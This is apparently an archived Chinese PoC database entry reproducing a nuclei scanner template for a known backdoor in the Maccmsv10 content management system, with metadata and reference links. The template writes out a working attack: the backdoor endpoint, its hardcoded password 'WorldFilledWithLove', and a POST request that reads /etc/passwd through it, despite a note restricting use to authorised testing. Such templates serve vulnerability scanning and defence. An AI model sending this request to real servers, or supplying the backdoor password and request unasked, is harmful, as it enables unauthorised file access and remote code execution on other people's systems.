---
title: 'maccmsv10-backdoor: Maccmsv10 - Backdoor Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Maccmsv10
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/backdoor/maccmsv10-backdoor.yaml
biupoc_url: https://poc.biu.life/ti/pmdUmb45Tw7as0YnJMQz3ZZUs0r6JqmRhXAg-Gnq7-PMoLj6dpMUPzuaK-oc8M82f0YlV5zwcBgIL0nnCAcNlOprprjoa3PDYTE
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/maccmsv10-backdoor.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.2.2
- https://github.com/projectdiscovery/nuclei-templates/commits?after=9ca3b359a4a6d5768ae4c6643fa2863b7a60c3fc+34
- https://github.com/Elsfa7-110/kenzer-templates
- https://www.maccms.la/guide/security
- https://github.com/cc8700619/poc
- https://blog.xlab.qianxin.com/funnull-resurfaces-exposing-ringh23-arsenal-and-maccms-supply-chain-attacks/
- https://app.opencve.io/cve/?vendor=maccms
---

# maccmsv10-backdoor: Maccmsv10 - Backdoor Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pmdUmb45Tw7as0YnJMQz3ZZUs0r6JqmRhXAg-Gnq7-PMoLj6dpMUPzuaK-oc8M82f0YlV5zwcBgIL0nnCAcNlOprprjoa3PDYTE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Maccmsv10
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Maccmsv10 contains a backdoor which can be exploited by remote attackers. The backdoor is accessible via the '/index.php/bbs/index/download' endpoint and the special 'getpwd' parameter value of 'WorldFilledWithLove'. Exploitation of this vulnerability will allow remote attackers to execute code.

## PoC

```yaml
id: maccmsv10-backdoor

info:
  name: Maccmsv10 - Backdoor Remote Code Execution
  author: princechaddha
  severity: critical
  description: Maccmsv10 contains a backdoor which can be exploited by remote attackers. The backdoor is accessible via the '/index.php/bbs/index/download' endpoint and the special 'getpwd' parameter value of 'WorldFilledWithLove'. Exploitation of this vulnerability will allow remote attackers to execute code.
  reference:
    - https://github.com/chaitin/xray/blob/master/pocs/maccmsv10-backdoor.yml
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: maccmsv10,rce,backdoor,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/index.php/bbs/index/download?url=/etc/passwd&name=1.txt&local=1"

    body: "getpwd=WorldFilledWithLove"

    headers:
      Content-Type: application/x-www-form-urlencoded

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "扫描后门"
          - "反弹端口"
          - "文件管理"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450221009179aa5e15bdc6a58832576cd2af5956039295933ec59a1ea76ee0e5e08203f702202062d354d456f7aea43171f097c947e22190ff46ab720d919babca80ea45e288:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_maccmsv10-backdoor-maccmsv10-backdoor-remote-code-execution.yaml`](../../pocs/2025/2025_maccmsv10-backdoor-maccmsv10-backdoor-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/backdoor/maccmsv10-backdoor.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/maccmsv10-backdoor.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.2.2
- https://github.com/projectdiscovery/nuclei-templates/commits?after=9ca3b359a4a6d5768ae4c6643fa2863b7a60c3fc+34
- https://github.com/Elsfa7-110/kenzer-templates
- https://www.maccms.la/guide/security
- https://github.com/cc8700619/poc
- https://blog.xlab.qianxin.com/funnull-resurfaces-exposing-ringh23-arsenal-and-maccms-supply-chain-attacks/
- https://app.opencve.io/cve/?vendor=maccms
